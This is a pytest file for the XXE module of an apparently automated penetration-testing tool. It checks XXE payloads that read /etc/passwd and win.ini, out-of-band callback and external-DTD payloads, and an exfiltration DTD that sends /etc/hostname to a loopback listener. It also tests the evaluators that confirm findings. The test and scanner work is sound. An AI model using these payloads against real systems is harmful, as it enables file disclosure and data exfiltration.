"""Tests for the XXE probe module and its evaluators."""
from __future__ import annotations

import urllib.request

from pentagent.exploit import xxe
from pentagent.exploit.evaluate import evaluate
from pentagent.exploit.payloads import CATALOG, probes_for
from pentagent.oob import OOBListener

_PASSWD = "root:x:0:0:root:/root:/bin/bash\n"


def test_in_band_payload_shape():
    p = xxe.xxe_file_read("file:///etc/passwd")
    assert p.evaluator == "xxe_file"
    assert "<!DOCTYPE data [" in p.body
    assert 'SYSTEM "file:///etc/passwd"' in p.body
    assert "&xxe;" in p.body
    assert p.body.startswith("<?xml")


def test_in_band_custom_target_entity_root():
    p = xxe.xxe_file_read("file:///c:/windows/win.ini", root="root", entity="e")
    assert "<!DOCTYPE root [" in p.body
    assert 'ENTITY e SYSTEM "file:///c:/windows/win.ini"' in p.body
    assert "<root>&e;</root>" in p.body


def test_evaluator_xxe_file_confirms_on_passwd():
    v = evaluate(
        evaluator="xxe_file", vuln_class="xxe", canary="", payload="",
        baseline="<data></data>", response=f"<data>{_PASSWD}</data>",
    )
    assert v.confirmed and v.confidence >= 0.8


def test_evaluator_xxe_file_negative_without_signature():
    v = evaluate(
        evaluator="xxe_file", vuln_class="xxe", canary="", payload="",
        baseline="", response="<data></data>",
    )
    assert not v.confirmed


def test_evaluator_xxe_file_ignores_baseline_passwd():
    # If the baseline already carried the signature it is not proof of injection.
    v = evaluate(
        evaluator="xxe_file", vuln_class="xxe", canary="", payload="",
        baseline=_PASSWD, response=_PASSWD,
    )
    assert not v.confirmed


def test_evaluator_xxe_oob_never_positive_in_band():
    v = evaluate(
        evaluator="xxe_oob", vuln_class="xxe", canary="", payload="",
        baseline="", response="anything",
    )
    assert not v.confirmed


def test_catalog_has_in_band_xxe():
    assert "xxe" in CATALOG
    pairs = probes_for("xxe", canary="UNUSED")
    assert pairs and pairs[0][0].evaluator == "xxe_file"
    # uses_canary is False, so the payload is passed through verbatim.
    assert "file:///etc/passwd" in pairs[0][1]


def test_looks_like_xml_endpoint():
    assert xxe.looks_like_xml_endpoint("application/xml")
    assert xxe.looks_like_xml_endpoint("text/xml; charset=utf-8")
    assert xxe.looks_like_xml_endpoint("image/svg+xml")
    assert xxe.looks_like_xml_endpoint(None, '<?xml version="1.0"?><a/>')
    assert xxe.looks_like_xml_endpoint(None, "<soap:Envelope xmlns:soap='..'>")
    assert not xxe.looks_like_xml_endpoint("application/json")
    assert not xxe.looks_like_xml_endpoint(None, "{ }")


def test_oob_callback_payload_embeds_canary_url():
    p = xxe.oob_callback_payload("http://127.0.0.1:9/abcdef0123", token="abcdef0123")
    assert "<!ENTITY % oob SYSTEM" in p.body
    assert "%oob;" in p.body
    assert "http://127.0.0.1:9/abcdef0123" in p.body
    assert p.token == "abcdef0123"
    assert p.evaluator == "xxe_oob"


def test_oob_external_dtd_payload():
    p = xxe.oob_external_dtd_payload("http://127.0.0.1:9/t/evil.dtd", token="t")
    assert "<!ENTITY % remote SYSTEM" in p.body
    assert "%remote;" in p.body


def test_oob_exfil_dtd_structure():
    dtd = xxe.oob_exfil_dtd("http://127.0.0.1:9/c", file="file:///etc/hostname")
    assert "file:///etc/hostname" in dtd
    assert "%eval;" in dtd and "%exfil;" in dtd


def test_billion_laughs_excluded_is_documented():
    msg = xxe.billion_laughs_excluded()
    assert "denial" in msg.lower() or "dos" in msg.lower()


def test_confirm_oob_live_callback():
    # Stand up a real listener, fire the canary URL as a vulnerable parser
    # would, and confirm the verdict flips.
    with OOBListener(host="127.0.0.1", port=0) as lis:
        payload = xxe.oob_probe(lis)
        canary_url = payload.body.split('SYSTEM "', 1)[1].split('"', 1)[0]
        urllib.request.urlopen(canary_url, timeout=2).read()  # noqa: S310 (loopback test)
        v = xxe.confirm_oob(lis, payload.token, timeout=3.0)
        assert v.confirmed and v.vuln_class == "xxe"


def test_confirm_oob_times_out_without_callback():
    with OOBListener(host="127.0.0.1", port=0) as lis:
        payload = xxe.oob_probe(lis)
        v = xxe.confirm_oob(lis, payload.token, timeout=0.3)
        assert not v.confirmed
